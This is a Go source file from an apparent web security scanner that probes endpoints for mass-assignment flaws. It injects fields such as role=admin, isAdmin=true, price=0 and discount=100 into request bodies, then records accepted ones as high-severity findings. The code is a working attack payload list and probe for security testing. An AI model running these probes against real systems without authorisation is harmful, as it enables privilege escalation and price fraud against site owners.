package authz

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"

	"github.com/pratik90908/ARES/internal/database"
	"github.com/pratik90908/ARES/internal/exchange"
	"github.com/pratik90908/ARES/internal/identity"
	"github.com/pratik90908/ARES/internal/model"
	"github.com/pratik90908/ARES/internal/validate"
)

// MassAssignResult is compact pack output.
type MassAssignResult struct {
	Target      string         `json:"target"`
	Interesting bool           `json:"interesting"`
	Class       string         `json:"class,omitempty"`
	Reason      string         `json:"reason"`
	Field       string         `json:"field,omitempty"`
	Evidence    []string       `json:"evidence,omitempty"`
	Finding     *model.Finding `json:"finding,omitempty"`
	Compact     map[string]any `json:"compact"`
}

// Dangerous privilege / price fields to try (generic).
var massFields = []struct {
	Key string
	Val any
}{
	{"role", "admin"},
	{"isAdmin", true},
	{"is_admin", true},
	{"admin", true},
	{"privilege", "admin"},
	{"permissions", []string{"admin", "*"}},
	{"price", 0},
	{"amount", 0},
	{"total", 0.01},
	{"discount", 100},
	{"verified", true},
	{"email_verified", true},
	{"active", true},
	{"user_type", "admin"},
	{"account_type", "premium"},
}

// RunMassAssign captures baseline body, injects privilege/price fields, diffs response.
func RunMassAssign(ctx context.Context, ex *exchange.Engine, lab *identity.Lab, db *database.DB, target, method, body, identityID string) (MassAssignResult, error) {
	if method == "" {
		method = "POST"
	}
	res := MassAssignResult{Target: target}
	if body == "" {
		body = `{}`
	}
	headers := map[string]string{"Content-Type": "application/json"}
	base, err := ex.Capture(ctx, method, target, body, headers, identityID)
	if err != nil {
		return res, err
	}
	res.Evidence = append(res.Evidence, base.ID)

	for _, f := range massFields {
		mut := injectJSONField(body, f.Key, f.Val)
		probe, err := ex.MutateWith(ctx, base, exchange.MutateOpts{
			IdentityID: identityID,
			Body:       &mut,
			Headers:    headers,
			Method:     method,
		})
		if err != nil {
			continue
		}
		res.Evidence = append(res.Evidence, probe.ID)
		// Signal: field reflected in response AND status success, or role elevated language
		if probe.StatusCode >= 200 && probe.StatusCode < 300 {
			hit := false
			low := strings.ToLower(probe.BodyPreview)
			keyLow := strings.ToLower(f.Key)
			if strings.Contains(low, keyLow) && (strings.Contains(low, "admin") || strings.Contains(low, "true") || strings.Contains(probe.BodyPreview, "0") || strings.Contains(low, "premium")) {
				// stronger if baseline lacked the elevated value
				if !strings.Contains(strings.ToLower(base.BodyPreview), "admin") && strings.Contains(low, "admin") {
					hit = true
				}
				if f.Key == "price" || f.Key == "amount" || f.Key == "total" || f.Key == "discount" {
					if probe.BodyHash != base.BodyHash {
						hit = true
					}
				}
				if strings.Contains(low, `"`+keyLow+`"`) && probe.BodyHash != base.BodyHash {
					hit = true
				}
			}
			if hit {
				res.Interesting = true
				res.Class = "mass_assign"
				res.Field = f.Key
				res.Reason = fmt.Sprintf("injected field %q accepted / reflected with elevated semantics", f.Key)
				sig := validate.Signal{
					Class: "mass_assign", Pack: "authz.mass_assign",
					Tags:      []string{"authz", "mass_assign", "pack:authz.mass_assign", "confirmed"},
					Confirmed: true, Confidence: 0.75, Severity: "high",
					Target: target, Param: f.Key, Reason: res.Reason,
				}
				pr, _ := validate.Promote(ctx, db, sig,
					fmt.Sprintf("Mass assignment (%s) on %s", f.Key, target),
					"Client-controlled privileged fields may allow privilege escalation or price manipulation.",
					fmt.Sprintf("ares pack run authz.mass_assign --target %q --body %q\nField: %s", target, body, f.Key),
					[]string{base.ID, probe.ID}, validate.PromoteOpts{})
				if pr.Finding != nil {
					res.Finding = pr.Finding
				}
				res.Compact = map[string]any{
					"interesting": true, "class": res.Class, "field": f.Key,
					"reason": res.Reason, "a": base.Compact(), "b": probe.Compact(),
					"promoted": pr.Created, "impact": pr.Decision.Impact, "skipped": pr.Skipped,
				}
				return res, nil
			}
		}
	}
	res.Reason = "no mass-assignment signal on common privilege/price fields"
	res.Compact = map[string]any{"interesting": false, "reason": res.Reason, "tried": len(massFields)}
	_ = lab
	return res, nil
}

func injectJSONField(body, key string, val any) string {
	body = strings.TrimSpace(body)
	raw, err := json.Marshal(val)
	if err != nil {
		raw = []byte(`true`)
	}
	if body == "" || body == "{}" {
		return fmt.Sprintf(`{%q:%s}`, key, string(raw))
	}
	// try parse as object
	var m map[string]json.RawMessage
	if err := json.Unmarshal([]byte(body), &m); err == nil {
		m[key] = raw
		out, err := json.Marshal(m)
		if err == nil {
			return string(out)
		}
	}
	// crude insert
	if strings.HasSuffix(body, "}") {
		inner := strings.TrimSpace(body[:len(body)-1])
		if strings.HasSuffix(inner, "{") {
			return fmt.Sprintf(`{%q:%s}`, key, string(raw))
		}
		if !strings.HasSuffix(inner, ",") {
			inner += ","
		}
		return inner + fmt.Sprintf(`%q:%s}`, key, string(raw))
	}
	return body
}
